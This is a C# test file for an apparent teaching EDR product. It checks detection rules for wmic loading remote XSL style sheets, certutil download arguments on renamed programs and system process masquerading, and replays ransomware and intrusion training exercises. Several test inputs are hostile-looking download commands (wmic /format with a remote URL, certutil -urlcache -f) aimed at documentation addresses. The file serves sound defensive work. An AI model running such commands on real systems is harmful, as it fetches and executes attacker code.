using System.Text.Json;
using BruceEDR.Core;
using BruceEDR.Detection;
using BruceEDR.Education;
using BruceEDR.Replay;
using Xunit;

namespace BruceEDR.Tests;

/// <summary>
/// The three rules the Mastery incidents needed because no shipped rule honestly covered their technique: a remote
/// style sheet loaded by wmic.exe, certutil's download arguments on a program with another name, and a Windows system
/// process name in the wrong place or under the wrong parent. Each is shown to fire on the behaviour and to stay quiet on
/// the genuine thing beside it. In the replay-alone collection because a rule's regex has a 25 ms budget.
/// </summary>
[Collection(ReplayAloneCollection.Name)]
public sealed class MasteryRuleTests
{
    private const string Wmic = "wmic-remote-xsl-script";
    private const string Renamed = "certutil-arguments-on-a-renamed-program";
    private const string Masquerade = "system-process-name-masquerade";

    private static string Start(int at, int pid, int parent, string name, string image, string cmd)
        => JsonSerializer.Serialize(new { at, kind = "ProcessStart", pid, parentPid = parent, processName = name, imagePath = image, commandLine = cmd });

    private static TeachingFixtures.Replayed Run(params string[] events)
    {
        var lines = new List<string> { """{"meta":{"name":"rule-probe","start":"2026-01-01T00:00:00Z","expect":[]}}""" };
        lines.AddRange(events);
        var scenario = TraceFormat.Parse(lines, "rule-probe", out var warnings);
        Assert.Empty(warnings);
        return TeachingFixtures.Replay(scenario, TeachingFixtures.ShippedRules());
    }

    private static bool Fired(TeachingFixtures.Replayed r, int pid, string rule)
        => r.Engine.SnapshotOne(pid)!.ReasonLog.Any(x => x.RuleId == rule);

    private static string Explorer(int at = 0) => Start(at, 100, 4, "explorer.exe", @"C:\Windows\explorer.exe", @"C:\Windows\explorer.exe");

    [Fact]
    public void The_three_rules_ship_in_the_core_pack_with_techniques_and_honest_false_positives()
    {
        var rules = TeachingFixtures.ShippedRules().Rules;
        foreach (var id in new[] { Wmic, Renamed, Masquerade })
        {
            var r = rules.Single(x => x.Id == id);
            Assert.True(r.Score is >= 40 and < 70, id + " must warn on its own and need company to contain");
            Assert.NotEmpty(r.Techniques);
            Assert.NotEmpty(r.FalsePositives);
            Assert.True(AttackCatalog.IsKnown(r.Techniques[0]), id + ": " + r.Techniques[0] + " is not in the ATT&CK table");
        }
        // They are appended: the rules that came before keep their place in the pack.
        var ids = rules.Select(x => x.Id).ToList();
        Assert.True(ids.IndexOf(Wmic) > ids.IndexOf("recovery-boot-repair-disabled"));
        Assert.True(ids.IndexOf(Renamed) > ids.IndexOf(Wmic));
        Assert.True(ids.IndexOf(Masquerade) > ids.IndexOf(Renamed));
    }

    [Theory]
    [InlineData(@"wmic.exe os get /format:""http://198.51.100.60/ms/update.xsl""")]
    [InlineData(@"wmic process list /FORMAT:'https://198.51.100.60/x.xsl'")]
    [InlineData(@"wmic os get /format: ""\\192.0.2.15\share\x.xsl""")]
    public void A_wmic_that_loads_a_style_sheet_from_the_network_warns(string command)
    {
        var r = Run(Explorer(), Start(1000, 200, 100, "wmic.exe", @"C:\Windows\System32\wbem\WMIC.exe", command));
        Assert.True(Fired(r, 200, Wmic));
        Assert.Contains(r.Verdicts, v => v.Snapshot.Pid == 200 && v.Verdict == Verdict.Warn);
        Assert.DoesNotContain(r.Verdicts, v => v.Verdict == Verdict.Quarantine);
    }

    [Theory]
    [InlineData(@"wmic.exe os get caption /format:list")]
    [InlineData(@"wmic.exe process get name,processid /format:csv")]
    [InlineData(@"wmic.exe process list /format:texttable.xsl")]
    [InlineData(@"wmic.exe product get name /format:""htable.xsl""")]
    [InlineData(@"wmic.exe qfe list brief /format:table")]
    public void Ordinary_wmic_formats_do_not(string command)
    {
        var r = Run(Explorer(), Start(1000, 200, 100, "wmic.exe", @"C:\Windows\System32\wbem\WMIC.exe", command));
        Assert.False(Fired(r, 200, Wmic));
    }

    [Fact]
    public void A_style_sheet_address_on_a_program_that_is_not_wmic_is_not_this_rule()
    {
        var r = Run(Explorer(), Start(1000, 200, 100, "tool.exe", @"C:\Tools\tool.exe", @"tool.exe /format:""http://198.51.100.60/x.xsl"""));
        Assert.False(Fired(r, 200, Wmic));
    }

    [Theory]
    [InlineData(@"igfxsvc.exe -urlcache -split -f http://198.51.100.70/a.dat C:\ProgramData\a.dat")]
    [InlineData(@"""C:\ProgramData\Intel\igfxsvc.exe"" -urlcache -f https://198.51.100.70/a.dat a.dat")]
    [InlineData(@"updater.exe -verifyctl -f -split ftp://198.51.100.70/a.crt")]
    public void Certutil_download_arguments_on_another_name_warn(string command)
    {
        var r = Run(Explorer(), Start(1000, 200, 100, Path.GetFileName(command.Split(' ')[0].Trim('"')), @"C:\ProgramData\Intel\igfxsvc.exe", command));
        Assert.True(Fired(r, 200, Renamed));
        Assert.DoesNotContain(r.Verdicts, v => v.Verdict == Verdict.Quarantine);
    }

    [Fact]
    public void The_real_certutil_is_the_other_rules_and_certutil_without_an_address_scores_nothing()
    {
        var real = Run(Explorer(), Start(1000, 200, 100, "certutil.exe", @"C:\Windows\System32\certutil.exe", @"certutil.exe -urlcache -split -f http://198.51.100.70/a.dat a.dat"));
        Assert.True(Fired(real, 200, "certutil-remote-download"));
        Assert.False(Fired(real, 200, Renamed));

        var store = Run(Explorer(), Start(1000, 200, 100, "certutil.exe", @"C:\Windows\System32\certutil.exe", @"certutil.exe -store -user My"));
        Assert.False(Fired(store, 200, Renamed));
        Assert.Equal(0, store.Engine.SnapshotOne(200)!.Score);

        var noAddress = Run(Explorer(), Start(1000, 200, 100, "igfxsvc.exe", @"C:\ProgramData\Intel\igfxsvc.exe", @"igfxsvc.exe -urlcache"));
        Assert.False(Fired(noAddress, 200, Renamed));
        var curl = Run(Explorer(), Start(1000, 200, 100, "curl.exe", @"C:\Windows\System32\curl.exe", @"curl.exe -L -o a.dat https://198.51.100.70/a.dat"));
        Assert.False(Fired(curl, 200, Renamed));
    }

    [Theory]
    [InlineData("svchost.exe", @"C:\ProgramData\Intel\Telemetry\svchost.exe", "svchost.exe -k netsvcs", "wrong folder")]
    [InlineData("taskhostw.exe", @"C:\Users\Public\Windows\System32\taskhostw.exe", "taskhostw.exe", "a folder whose tail looks like the system folder")]
    [InlineData("lsass.exe", @"C:\Windows\Temp\lsass.exe", "lsass.exe", "wrong folder")]
    [InlineData("RuntimeBroker.exe", @"C:\Users\student\AppData\Local\Temp\RuntimeBroker.exe", "RuntimeBroker.exe -Embedding", "wrong folder")]
    public void A_system_process_name_outside_the_system_folder_warns(string name, string image, string command, string why)
    {
        var r = Run(Explorer(), Start(1000, 200, 100, name, image, command));
        Assert.True(Fired(r, 200, Masquerade), why);
        Assert.DoesNotContain(r.Verdicts, v => v.Verdict == Verdict.Quarantine);
    }

    [Fact]
    public void The_right_file_with_the_wrong_parent_warns_and_the_right_parent_does_not()
    {
        string svchost = @"C:\Windows\System32\svchost.exe";
        // svchost.exe under services.exe is how Windows runs it; under cmd.exe, or under another svchost.exe, it is not.
        var r = Run(
            Start(0, 10, 4, "wininit.exe", @"C:\Windows\System32\wininit.exe", "wininit.exe"),
            Start(0, 20, 10, "services.exe", @"C:\Windows\System32\services.exe", @"C:\Windows\system32\services.exe"),
            Start(0, 21, 10, "lsass.exe", @"C:\Windows\System32\lsass.exe", @"C:\Windows\system32\lsass.exe"),
            Start(100, 30, 20, "svchost.exe", svchost, "svchost.exe -k netsvcs -p -s Schedule"),
            Start(200, 40, 30, "taskhostw.exe", @"C:\Windows\System32\taskhostw.exe", "taskhostw.exe"),
            Explorer(300),
            Start(400, 50, 100, "cmd.exe", @"C:\Windows\System32\cmd.exe", "cmd.exe"),
            Start(500, 60, 50, "svchost.exe", svchost, "svchost.exe -k netsvcs -p"),
            Start(600, 70, 100, "lsass.exe", @"C:\Windows\System32\lsass.exe", "lsass.exe"),
            Start(700, 80, 100, "services.exe", @"C:\Windows\System32\services.exe", "services.exe"));

        foreach (int genuine in new[] { 20, 21, 30, 40 })
            Assert.False(Fired(r, genuine, Masquerade), "pid " + genuine);
        foreach (int wrongParent in new[] { 60, 70, 80 })
            Assert.True(Fired(r, wrongParent, Masquerade), "pid " + wrongParent);
    }

    [Theory]
    [InlineData(@"C:\Windows\SysWOW64\dllhost.exe")]
    [InlineData(@"D:\Windows\System32\svchost.exe")]
    [InlineData(@"C:\Windows\WinSxS\amd64_microsoft-windows-services-svchost_31bf3856ad364e35_10.0.22621.1_none_0000000000000000\svchost.exe")]
    public void System_files_in_the_places_windows_keeps_them_do_not_warn(string image)
    {
        string name = Path.GetFileName(image);
        var r = Run(
            Start(0, 20, 4, "services.exe", @"C:\Windows\System32\services.exe", "services.exe"),
            Start(100, 200, 20, name, image, name));
        Assert.False(Fired(r, 200, Masquerade));
    }

    [Fact]
    public void A_name_that_only_looks_like_a_system_process_is_not_in_the_list_and_an_unknown_parent_is_not_a_wrong_one()
    {
        var other = Run(Explorer(), Start(1000, 200, 100, "svchosts.exe", @"C:\Tools\svchosts.exe", "svchosts.exe"));
        Assert.False(Fired(other, 200, Masquerade));
        // The parent was never seen start, so there is nothing to compare: the rule does not guess.
        var unknown = Run(Start(1000, 200, 999, "svchost.exe", @"C:\Windows\System32\svchost.exe", "svchost.exe -k netsvcs -p"));
        Assert.False(Fired(unknown, 200, Masquerade));
    }
}

/// <summary>
/// The six Mastery incidents (18 to 23) played as exercises through the real engine and the shipped rule packs: each
/// loads without a problem, shows the verdicts its text claims, is graded in full for the model answer and not for the
/// obvious wrong one, and carries nothing real. In the replay-alone collection because <c>rule:</c> expectations need the
/// regex budget a busy parallel run cannot promise. These tests read the Mastery files only, so they hold while other
/// units add incidents of their own.
/// </summary>
[Collection(ReplayAloneCollection.Name)]
public sealed class EducationContentCTests
{
    private static string Dir() => TeachingFixtures.RepoFile("Replay", "scenarios", "education");

    private static readonly int[] Numbers = { 18, 19, 20, 21, 22, 23 };

    private static IReadOnlyList<ExerciseIncident> Mastery()
    {
        var all = ExerciseCatalog.LoadDirectory(Dir(), out var problems);
        var mine = problems.Where(p => System.Text.RegularExpressions.Regex.IsMatch(p, @"^(18|19|20|21|22|23)-")).ToList();
        Assert.True(mine.Count == 0, string.Join("\n", mine));
        var list = all.Where(i => Numbers.Contains(i.Number)).OrderBy(i => i.Number).ToList();
        Assert.Equal(Numbers, list.Select(i => i.Number));
        return list;
    }

    private static ExerciseIncident One(int number) => Mastery().Single(i => i.Number == number);

    private static TimeSpan S(double seconds) => TimeSpan.FromSeconds(seconds);

    private static ExerciseReport Play(IReadOnlyList<ExerciseIncident> incidents, ScriptedLearner? learner, string set = "one", bool full = false)
    {
        var s = new ExerciseSession(incidents, TeachingFixtures.ShippedRules(), set, full);
        ExercisePlayer.RunToEnd(s, learner);
        return ExerciseReportBuilder.Build(s, new DateOnly(2026, 12, 17), "3.10.0");
    }

    private static ScriptedAction Act(int incident, LearnerActionKind kind, double afterAlert, ContainmentAction? how = null, int? pid = null)
        => new() { Incident = incident, Kind = kind, AfterAlert = S(afterAlert), Containment = how, Pid = pid };

    /// <summary>The obvious wrong containment tried first at 45 s, then the right one at <paramref name="rightAt"/> s after the first alert.</summary>
    private static ScriptedLearner WrongThenRight(ExerciseIncident i, ContainmentAction wrong, int? wrongPid, double rightAt)
    {
        var best = i.Info.Accept[0];
        return new ScriptedLearner(new[]
        {
            Act(i.Number, LearnerActionKind.Acknowledge, 20),
            Act(i.Number, LearnerActionKind.Contain, 45, wrong, wrongPid),
            Act(i.Number, LearnerActionKind.Contain, rightAt, best.Action, best.Pid),
            Act(i.Number, LearnerActionKind.Recover, rightAt + 15),
        });
    }

    // ------------------------------------------------------------------ the files themselves

    [Fact]
    public void Six_mastery_incidents_load_numbered_eighteen_to_twenty_three_and_only_the_tester_is_a_control()
    {
        var list = Mastery();
        Assert.All(list, i => Assert.Equal("Mastery", i.Info.Difficulty.ToString()));
        Assert.All(list, i => Assert.StartsWith("edu-" + i.Number.ToString("00"), i.Id));
        Assert.Equal(new[] { 23 }, list.Where(i => i.Info.FalsePositive).Select(i => i.Number));
        // Mastery incidents are long: 25 to 70 steps, and each says one main idea in its summary and what to notice.
        Assert.All(list, i => Assert.InRange(i.Scenario.Events.Count, 25, 70));
        Assert.All(list, i => Assert.InRange(i.Info.Notice.Count, 3, 5));
        Assert.All(list, i => Assert.InRange(i.Info.Story.Count, 6, 20));
        Assert.All(list, i => Assert.NotEmpty(i.Info.Techniques));
    }

    [Fact]
    public void Every_mastery_incident_passes_the_self_test_with_the_shipped_rules()
    {
        string tmp = Path.Combine(Path.GetTempPath(), "edu-content-c-" + Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(tmp);
        try
        {
            foreach (var i in Mastery()) File.Copy(i.File, Path.Combine(tmp, Path.GetFileName(i.File)));
            var w = new StringWriter();
            int exit = BruceEDR.Hosting.SelfTest.Run(TeachingFixtures.RepoFile("rules", "detection"), tmp, w, allowEmpty: true);
            string output = w.ToString();
            Assert.True(exit == 0, output);
            Assert.Equal(6, System.Text.RegularExpressions.Regex.Matches(output, @"\.jsonl\s+PASS").Count);
            Assert.DoesNotContain("warning:", output);
        }
        finally { Directory.Delete(tmp, recursive: true); }
    }

    [Fact]
    public void Every_process_a_mastery_incident_accepts_is_one_the_engine_flagged_so_the_learner_can_have_seen_it()
    {
        foreach (var i in Mastery())
        {
            var flagged = Replay(i).Verdicts.Select(v => v.Snapshot.Pid).ToHashSet();
            foreach (var a in i.Info.Accept.Where(a => a.Pid is not null))
                Assert.Contains(a.Pid!.Value, flagged);
        }
    }

    [Fact]
    public void Every_attack_names_rules_from_the_shipped_packs_and_the_control_asserts_every_pid_never_contains()
    {
        var shipped = TeachingFixtures.ShippedRules().Rules.Select(r => r.Id).ToHashSet(StringComparer.OrdinalIgnoreCase);
        foreach (var i in Mastery())
        {
            var expect = i.Scenario.Expect;
            Assert.All(expect, e => Assert.True(Expectation.IsWellFormed(e, out var err), $"{i.Id}: {e}: {err}"));
            var named = expect.Where(e => e.StartsWith("rule:", StringComparison.Ordinal) && !e.StartsWith("rule:builtin-", StringComparison.Ordinal)).ToList();
            Assert.NotEmpty(named);
            Assert.All(named, e => Assert.Contains(e["rule:".Length..e.IndexOf(":pid=", StringComparison.Ordinal)], shipped));
            if (i.Info.FalsePositive)
            {
                Assert.Contains(expect, e => e.StartsWith("warn:", StringComparison.Ordinal));
                foreach (int pid in i.Scenario.Events.Select(s => s.Signal.Pid).Distinct())
                    Assert.Contains($"no-quarantine:pid={pid}", expect);
            }
            else Assert.Contains(expect, e => e.StartsWith("quarantine:", StringComparison.Ordinal));
        }
    }

    [Fact]
    public void The_mastery_files_use_only_documentation_addresses_example_names_and_no_dashes()
    {
        var docNets = new[] { "192.0.2.", "198.51.100.", "203.0.113." };
        foreach (var i in Mastery())
        {
            string text = File.ReadAllText(i.File);
            Assert.DoesNotContain('\u2014', text);
            Assert.DoesNotContain('\u2013', text);
            foreach (var sig in i.Scenario.Events.Select(e => e.Signal))
            {
                if (sig.RemoteAddress is { } ip) Assert.Contains(docNets, n => ip.StartsWith(n, StringComparison.Ordinal));
                if (sig.Domain is { } d) Assert.Matches(@"(^|\.)example\.(org|net|com)$", d);
            }
            foreach (System.Text.RegularExpressions.Match m in System.Text.RegularExpressions.Regex.Matches(text, @"https?://([^/\s""'\\]+)"))
                Assert.True(docNets.Any(n => m.Groups[1].Value.StartsWith(n, StringComparison.Ordinal)) ||
                            System.Text.RegularExpressions.Regex.IsMatch(m.Groups[1].Value, @"(^|\.)example\.(org|net|com)$"), $"{i.Id}: {m.Groups[1].Value}");
            Assert.DoesNotContain("EICAR", text, StringComparison.OrdinalIgnoreCase);
        }
    }

    [Fact]
    public void The_installer_removes_each_mastery_incident_by_name_before_writing_it()
    {
        string wxs = File.ReadAllText(TeachingFixtures.RepoFile("installer", "Package.wxs"));
        foreach (var i in Mastery())
            Assert.Contains($"Name=\"{Path.GetFileName(i.File)}\"", wxs);
    }

    // ------------------------------------------------------------------ what the engine shows, per incident

    private static TeachingFixtures.Replayed Replay(ExerciseIncident i) => TeachingFixtures.Replay(i.Scenario, TeachingFixtures.ShippedRules());

    private static IEnumerable<int> Contained(TeachingFixtures.Replayed r)
        => r.Verdicts.Where(v => v.Verdict == Verdict.Quarantine).Select(v => v.Snapshot.Pid).Distinct();

    private static IReadOnlyList<int> Ancestors(TraceScenario s, int pid)
    {
        var parent = s.Events.Where(e => e.Signal.Kind == SignalKind.ProcessStart).GroupBy(e => e.Signal.Pid)
            .ToDictionary(g => g.Key, g => g.First().Signal.ParentPid);
        var chain = new List<int>();
        while (parent.TryGetValue(pid, out int p) && !chain.Contains(p)) { chain.Add(p); pid = p; }
        return chain;
    }

    [Fact]
    public void Incident_18_shows_five_chapters_in_two_process_trees_and_the_loudest_is_not_the_first_to_contain()
    {
        var i = One(18);
        var r = Replay(i);
        // Word warns first, the PowerShell it started is the first contain verdict, the encryptor is the last and the loudest.
        Assert.Equal(18200, r.Verdicts[0].Snapshot.Pid);
        Assert.Equal(Verdict.Warn, r.Verdicts[0].Verdict);
        Assert.Equal(new[] { 18300, 18420, 18620, 18630, 18810, 18800 }, Contained(r));
        Assert.Equal(18800, r.Engine.AllScores().OrderByDescending(kv => kv.Value).First().Key);
        foreach (int quiet in new[] { 18100, 18110, 18120, 18130, 18140, 18150, 18200 })
            Assert.DoesNotContain(r.Verdicts, v => v.Snapshot.Pid == quiet && v.Verdict == Verdict.Quarantine);

        // The encryptor is started by the Task Scheduler: its ancestors never include the PowerShell that made the task.
        Assert.Contains(18140, Ancestors(i.Scenario, 18800));
        Assert.DoesNotContain(18300, Ancestors(i.Scenario, 18800));
        foreach (int chapter in new[] { 18400, 18500, 18600, 18700 })
            Assert.Contains(18300, Ancestors(i.Scenario, chapter));

        // The accepted answers are the first process of the chain, not the loud ones.
        Assert.Contains(i.Info.Accept, a => a.Action == ContainmentAction.KillProcess && a.Pid == 18300);
        Assert.DoesNotContain(i.Info.Accept, a => a.Pid is 18800 or 18630 or 18420);
        Assert.NotEqual(18800, r.Verdicts.First(v => v.Verdict == Verdict.Quarantine).Snapshot.Pid);
        Assert.True(i.Info.Recovery.DamageAt > i.Info.AttackStart + S(300));   // about nine minutes of chapters before the first document is lost
    }

    [Fact]
    public void Incident_19_warns_three_times_on_ordinary_work_and_contains_only_the_install_script_chain()
    {
        var i = One(19);
        var r = Replay(i);
        var warns = r.Verdicts.Where(v => v.Verdict == Verdict.Warn).Select(v => v.Snapshot.Pid).Distinct().ToList();
        Assert.Contains(19360, warns);
        Assert.Contains(19375, warns);
        Assert.Contains(19380, warns);
        // The first alert is harmless work, not the attack: the learner has to tell them apart.
        Assert.Equal(19360, r.Verdicts[0].Snapshot.Pid);
        Assert.Equal(new[] { 19430 }, Contained(r));
        // A long, mostly silent day: dozens of processes never score at all.
        var scores = r.Engine.AllScores();
        Assert.True(scores.Count(kv => kv.Value == 0) >= 25, "the day is not noisy enough");
        // The needle has the same shape as a harmless install earlier in the day: node, cmd, node.
        Assert.Equal(new[] { 19245, 19240 }, Ancestors(i.Scenario, 19250).Take(2));
        Assert.Equal(new[] { 19410, 19400 }, Ancestors(i.Scenario, 19420).Take(2));
        // It starts a shell with a hidden window and an encoded command, which the harmless one never does.
        Assert.DoesNotContain(i.Scenario.Events, e => e.Signal.Kind == SignalKind.ProcessStart && Ancestors(i.Scenario, e.Signal.Pid).Contains(19240)
                                                      && e.Signal.ProcessName == "powershell.exe");
        Assert.Contains(i.Scenario.Events, e => e.Signal.Pid == 19430 && e.Signal.CommandLine.Contains("-w hidden", StringComparison.Ordinal)
                                                && e.Signal.CommandLine.Contains("-enc ", StringComparison.Ordinal));
        // Killing any of the three harmless warnings is wrong.
        Assert.DoesNotContain(i.Info.Accept, a => a.Pid is 19360 or 19375 or 19380);
        Assert.Contains(i.Info.Accept, a => a.Action == ContainmentAction.KillProcess && a.Pid == 19430);
    }

    [Fact]
    public void Incident_20_writes_no_file_and_runs_only_windows_tools_and_the_decoy_commands_are_quiet()
    {
        var i = One(20);
        Assert.DoesNotContain(i.Scenario.Events, e => e.Signal.Kind is SignalKind.FileCreate or SignalKind.FileDelete or SignalKind.FileRename or SignalKind.ImageLoad);
        // Everything that runs after the scene is a program under C:\Windows (wmic, powershell, rundll32, reg, schtasks, nltest...).
        foreach (var e in i.Scenario.Events.Where(e => e.Signal.Kind == SignalKind.ProcessStart && e.Signal.Pid >= 20150))
            Assert.StartsWith(@"C:\Windows\", e.Signal.ImagePath, StringComparison.OrdinalIgnoreCase);

        var r = Replay(i);
        Assert.Equal(20200, r.Verdicts[0].Snapshot.Pid);                    // wmic.exe is the first alert, from a rule written for it
        Assert.Contains(20300, Contained(r));
        Assert.DoesNotContain(20200, Contained(r));
        // The same commands, run by a colleague at her own console, never score; run under the hidden PowerShell they still do not.
        foreach (int tool in new[] { 20155, 20156, 20310, 20315, 20320, 20325 })
            Assert.Equal(0, r.Engine.SnapshotOne(tool)!.Score);
        Assert.Equal(20150, Ancestors(i.Scenario, 20155)[0]);
        Assert.Equal(20300, Ancestors(i.Scenario, 20310)[0]);
        // The ways back in hold only a command line.
        Assert.Contains(i.Scenario.Events, e => e.Signal.Kind == SignalKind.RegistryWrite && (e.Signal.Detail ?? "").Contains("powershell", StringComparison.Ordinal));
        // Removing persistence alone is not an accepted answer: the code is in memory and keeps running.
        Assert.DoesNotContain(i.Info.Accept, a => a.Action == ContainmentAction.RemovePersistence);
    }

    [Fact]
    public void Incident_21_catches_three_evasions_by_path_parent_and_arguments_and_leaves_the_genuine_processes_alone()
    {
        var i = One(21);
        var r = Replay(i);
        string Rules(int pid) => string.Join(",", r.Engine.SnapshotOne(pid)!.ReasonLog.Select(x => x.RuleId));
        Assert.Contains("certutil-arguments-on-a-renamed-program", Rules(21220));       // renamed tool: caught by its arguments
        Assert.Contains("system-process-name-masquerade", Rules(21240));                // wrong folder and wrong parent
        Assert.Contains("system-process-name-masquerade", Rules(21250));                // right file, wrong parent
        Assert.Contains("system-process-name-masquerade", Rules(21260));                // right parent, lookalike folder
        // The genuine ones beside them score nothing, though they share the names.
        foreach (int genuine in new[] { 21110, 21115, 21120, 21125, 21130, 21135, 21310 })
            Assert.Equal(0, r.Engine.SnapshotOne(genuine)!.Score);
        var names = i.Scenario.Events.Where(e => e.Signal.Kind == SignalKind.ProcessStart).GroupBy(e => e.Signal.ProcessName, StringComparer.OrdinalIgnoreCase);
        Assert.True(names.Single(g => g.Key == "svchost.exe").Count() >= 5, "the name must be shared by genuine and false processes");
        // The right answers are the implant, its starter and isolation. Genuine service hosts are never accepted.
        Assert.DoesNotContain(i.Info.Accept, a => a.Pid is 21120 or 21125 or 21135 or 21130 or 21250 or 21260);
        Assert.Contains(i.Info.Accept, a => a.Action == ContainmentAction.KillProcess && a.Pid == 21240);
    }

    [Fact]
    public void Incident_22_has_two_attacks_the_loud_one_first_and_the_one_that_costs_more_second()
    {
        var i = One(22);
        var r = Replay(i);
        // The stealer reaches the contain verdict first and loudest; the encryptor's early alerts only warn.
        Assert.Equal(22200, r.Verdicts[0].Snapshot.Pid);
        var quarantineAt = r.Verdicts.Select((v, n) => (v, n)).First(x => x.v.Verdict == Verdict.Quarantine).v.Snapshot.Pid;
        Assert.Equal(22200, quarantineAt);
        var early = r.Verdicts.TakeWhile(v => v.Snapshot.Pid != 22310).Where(v => v.Snapshot.Pid is 22320 or 22330).ToList();
        Assert.All(early, v => Assert.Equal(Verdict.Warn, v.Verdict));
        Assert.Contains(22310, Contained(r));
        // Different accounts, different trees: the two attacks share no ancestor beyond the start of the machine.
        Assert.Empty(Ancestors(i.Scenario, 22200).Intersect(Ancestors(i.Scenario, 22310)));
        // Only the encryptor's answers are accepted. Isolation and a network block reach the upload, not a program already working on the disk.
        Assert.DoesNotContain(i.Info.Accept, a => a.Action is ContainmentAction.IsolateHost or ContainmentAction.BlockNetwork or ContainmentAction.DisableAccount);
        Assert.DoesNotContain(i.Info.Accept, a => a.Pid == 22200);
        Assert.Contains(i.Info.Accept, a => a.Action == ContainmentAction.SuspendProcess && a.Pid == 22310);
        // The cost of each: the leak has already started (exposure) and the damage comes about a minute later.
        Assert.True(i.Info.ExposureAt < i.Info.Recovery.DamageAt);
        Assert.True(i.Info.Recovery.BackupAge + i.Info.Recovery.DamageAt!.Value > i.Info.Recovery.Rpo);
    }

    [Fact]
    public void Incident_23_names_the_scope_in_the_text_and_every_fact_in_the_trace_matches_it()
    {
        var i = One(23);
        Assert.True(i.Info.FalsePositive);
        Assert.Empty(i.Info.Accept);
        string scope = i.Info.Notice[0];
        Assert.Contains("LAB\\pt-svc01", scope, StringComparison.Ordinal);
        Assert.Contains("192.0.2.77", scope, StringComparison.Ordinal);
        Assert.Contains("192.0.2.15", scope, StringComparison.Ordinal);
        Assert.Contains("14:00 to 17:00", scope, StringComparison.Ordinal);
        Assert.Contains("LSASS", scope, StringComparison.Ordinal);
        // The window holds the trace: it starts after 14:00 and ends well before 17:00 on the day the record names.
        Assert.Equal(new DateTime(2026, 5, 26, 14, 12, 0, DateTimeKind.Utc), i.Scenario.StartUtc);
        Assert.True(i.Scenario.StartUtc + i.Scenario.Duration < new DateTime(2026, 5, 26, 17, 0, 0, DateTimeKind.Utc));
        // Every process started by the tester's session belongs to the account in the record; nobody else's does.
        var starts = i.Scenario.Events.Where(e => e.Signal.Kind == SignalKind.ProcessStart && Ancestors(i.Scenario, e.Signal.Pid).Contains(23120)).ToList();
        Assert.NotEmpty(starts);
        Assert.All(starts, e => Assert.Equal("LAB\\pt-svc01", e.Signal.User));
        // The only addresses reached are the two the record names.
        var addresses = i.Scenario.Events.Where(e => e.Signal.Kind == SignalKind.NetworkConnect).Select(e => e.Signal.RemoteAddress).Distinct().ToList();
        Assert.Equal(new[] { "192.0.2.15", "192.0.2.77" }, addresses.OrderBy(a => a, StringComparer.Ordinal));
        // The record does not allow opening LSASS, and the trace never does.
        Assert.DoesNotContain(i.Scenario.Events, e => e.Signal.Kind == SignalKind.ProcessAccess);
        // What was added is removed again: the service and the task.
        Assert.Contains(i.Scenario.Events, e => e.Signal.CommandLine.Contains("delete chksvc", StringComparison.Ordinal));
        Assert.Contains(i.Scenario.Events, e => e.Signal.CommandLine.Contains("schtasks /delete", StringComparison.Ordinal));
        // It warns, several times, and never reaches the contain verdict.
        var r = Replay(i);
        Assert.True(r.Verdicts.Count(v => v.Verdict == Verdict.Warn) >= 4);
        Assert.Empty(Contained(r));
        // The lesson is the record, not tuning: the text says not to add an exemption.
        Assert.Contains("exemption", i.Info.BestContainment, StringComparison.OrdinalIgnoreCase);
    }

    // ------------------------------------------------------------------ the learner's grade

    [Fact]
    public void The_model_answer_earns_full_marks_on_every_mastery_incident_alone_and_together()
    {
        foreach (var i in Mastery())
        {
            var r = Play(new[] { i }, ScriptedLearner.ModelAnswer(new[] { i }));
            Assert.Equal(100, r.Grade.Percent);
            Assert.Equal("A", r.Grade.Letter);
            var inc = r.Incidents.Single();
            Assert.Equal(i.Info.FalsePositive ? IncidentOutcome.FalsePositiveHandled : IncidentOutcome.Contained, inc.Outcome);
            if (!i.Info.FalsePositive)
            {
                Assert.True(inc.RtoMet);
                Assert.False(inc.DamageDone);
            }
        }

        var all = Mastery();
        var set = Play(all, ScriptedLearner.ModelAnswer(all), "Mastery", full: true);
        Assert.Equal(5, set.Metrics.AttacksContained);
        Assert.Equal(5, set.Metrics.AttacksDetected);
        Assert.Equal(0, set.Metrics.Misses);
        Assert.Equal(1, set.Metrics.FalsePositivesHandled);
        Assert.Equal(5, set.Metrics.RtoMet);
        Assert.Equal(2, set.Metrics.RpoTotal);      // incidents 18 and 22 put documents at risk
        Assert.Equal(2, set.Metrics.RpoMet);
        Assert.Equal(100, set.Grade.Percent);
    }

    [Theory]
    [InlineData(18, ContainmentAction.KillProcess, 18800, 90)]       // the loudest process, the encryptor
    [InlineData(19, ContainmentAction.KillProcess, 19360, 90)]       // a colleague's harmless download
    [InlineData(20, ContainmentAction.RemovePersistence, 20300, 90)] // the Run value, with the code still running
    [InlineData(21, ContainmentAction.KillProcess, 21120, 90)]       // the genuine Task Scheduler service host
    [InlineData(22, ContainmentAction.IsolateHost, null, 48)]        // cuts the leak, not the encryptor (three seconds from the first rename: any longer and the documents go)
    public void The_obvious_wrong_containment_first_costs_the_grade_and_is_reported_as_wrong(int number, ContainmentAction wrong, int? pid, double rightAt)
    {
        var i = One(number);
        var r = Play(new[] { i }, WrongThenRight(i, wrong, pid, rightAt));
        var inc = r.Incidents.Single();
        Assert.Equal(IncidentOutcome.ContainedAfterWrongAction, inc.Outcome);
        Assert.True(r.Grade.Percent < 100);
        Assert.True(r.Grade.Percent >= 70, "the second, right answer still earns something: " + r.Grade.Percent);
        Assert.Equal(1, r.Metrics.WrongContainments);
        Assert.Contains(inc.Walkthrough, w => w.ByLearner && w.Event.Contains("not one of the right answers", StringComparison.Ordinal));
    }

    [Fact]
    public void Choosing_the_loud_process_in_incident_18_and_then_waiting_loses_the_documents()
    {
        var i = One(18);
        var s = new ExerciseSession(new[] { i }, TeachingFixtures.ShippedRules(), "one", false);
        // Contains the encryptor at 45 s, finds the real foothold only ten minutes after the first alert (after the first rename).
        var learner = WrongThenRight(i, ContainmentAction.KillProcess, 18800, rightAt: 600);
        ExercisePlayer.RunToEnd(s, learner);
        var inc = ExerciseReportBuilder.Build(s, new DateOnly(2026, 12, 17), "3.10.0").Incidents.Single();
        Assert.True(inc.DamageDone);
        Assert.False(inc.RpoMet);
        Assert.False(inc.RtoMet);                                   // 20 hours to restore against a 12 hour target
        Assert.Equal(i.Info.Recovery.BackupAge + i.Info.Recovery.DamageAt!.Value, inc.DataLossWindow);
        Assert.True(inc.DataExposed);
    }

    [Fact]
    public void Containing_the_cheaper_attack_first_in_incident_22_lets_the_encryptor_run()
    {
        var i = One(22);
        var wrongFirst = Play(new[] { i }, WrongThenRight(i, ContainmentAction.IsolateHost, null, rightAt: 120));
        var inc = wrongFirst.Incidents.Single();
